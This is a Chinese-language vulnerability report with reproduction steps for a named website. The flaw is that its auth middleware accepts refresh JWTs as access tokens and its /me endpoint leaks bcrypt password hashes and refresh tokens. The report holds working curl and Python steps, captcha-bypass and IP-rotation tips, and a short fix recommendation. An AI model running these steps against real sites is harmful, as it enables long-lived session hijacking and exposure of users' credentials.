# growi.gg：x-auth-token 中间件不校验 JWT type（refresh 令牌可当 access 令牌用）

适用面：Node/Express + Mongoose（24 位 hex ObjectId）+ 自研 `x-auth-token` 头鉴权、同时签发 access/refresh 两种 JWT 的站。典型实现缺陷是中间件只做 `jwt.verify()` 后取 `payload._id` 查库，**不比较 `payload.type`**。

## 前置条件

- 任一已注册账号的 **refreshToken**（注册/登录响应返回，客户端存 localStorage；refresh payload 形如 `{"_id":"<24hex>","type":"refresh","iat":...,"exp":...}`，有效期 30 天）。
- 注册走 `POST /api/auth/credentials/register`，需 Cloudflare Turnstile token（打码平台可自助过）。
- 建议限速 ≥2-3 秒/请求，429 就退避或换出口。

## 步骤 1：取 refreshToken

```
curl -s -X POST https://growi.gg/api/auth/credentials/register \
  -H 'Content-Type: application/json' \
  -d '{"email":"<random>@example.com","password":"<PASS>","username":"<random>","captcha":"<Turnstile token>"}'
# → 200 {"success":true,"token":"eyJ...","refreshToken":"eyJ...","user":{"_id":"<24hex>",...}}
```

把 refreshToken 的第二段 base64url 解出来确认类型：

```
python3 -c "
import base64,json,sys
p=sys.argv[1].split('.')[1]; p+='='*(-len(p)%4)
print(json.loads(base64.urlsafe_b64decode(p)))" <refreshToken>
# 期望 {"_id":"<24hex>","type":"refresh","iat":...,"exp":...}，exp-iat=2592000（30 天）
```

## 步骤 2：把 refreshToken 塞进 x-auth-token（核心验证）

```
curl -s https://growi.gg/api/auth/me \
  -H 'x-auth-token: <上面的 refreshToken>'
```

**判据**：HTTP 200，`{"success":true,"user":{...,"_id":"<与令牌 _id 相同>","local":{"email":"...","password":"$2a$10$..."},"refreshTokens":["eyJ..."]}}`

- 200 且 `user._id` 等于 refresh payload 里的 `_id` → 中间件接受了 refresh 类型令牌。
- 响应里同时出现 `local.password`（bcrypt cost=10 哈希）与 `refreshTokens` 明文数组 → 敏感字段随每个 /me 请求下发；
- 离线校验哈希真实性：`python3 -c "import bcrypt;print(bcrypt.checkpw(b'<PASS>', b'$2a$10$...'))"` → True，证明是真实密码哈希而非占位/前端拼接。

## 对照实验（判定必要）

- 同账号的 access JWT（payload 无 `type`，exp 365 天）请求同接口 → 同样 200 同 `_id`。说明两条路径都通，差别仅在令牌类型未被区分。
- 不带 `x-auth-token` → 401 `"Authorization denied."`（证明接口仍需认证，不是全局放行）。
- 篡改签名一个字符 → 401（证明验签仍然生效，问题只在 type 未校验）。

## 影响

- access/refresh 令牌边界失效：任何"refresh 只能换新 access、不能直接访问业务接口"的假设都不成立；若 access 侧有短时效/风控策略，refresh（30 天）可绕过。
- 与同站「refresh 不轮换 / access 365 天 / 登出与封号不吊销」叠加 → 一份 refreshToken 副本即长期全站会话。
- /me 每次下发 bcrypt 哈希 + 明文 refreshTokens：一旦叠加任意"读取他人用户对象"的越权面，等价于批量拿到他人密码哈希与可续期的 refreshToken。

## 失败时常见原因

- 返回 401 `Refresh token not found`：该 refresh 已被 `/api/auth/refresh/logout` 吊销（吊销后连 refresh 端点也拒），重新登录取新对。
- 返回 401 但 token 未过期：检查请求头是否写成 `Authorization: Bearer`（本站只认 `x-auth-token`），以及是否有反向代理剥离自定义头。
- 返回 500：`_id` 非 24 位 hex（Mongo ObjectId 解析失败），别误判成"鉴权生效"。
- 偶发 429/403：注册环节 Turnstile 或 CDN 限速，换出口 IP + 降频。

## 修复建议（供报告引用）

认证中间件必须校验 `payload.type==="access"`（并校验 aud/iss），refresh 令牌仅允许提交给 refresh 端点；/api/auth/me 序列化时剔除 `local.password` 与 `refreshTokens`。
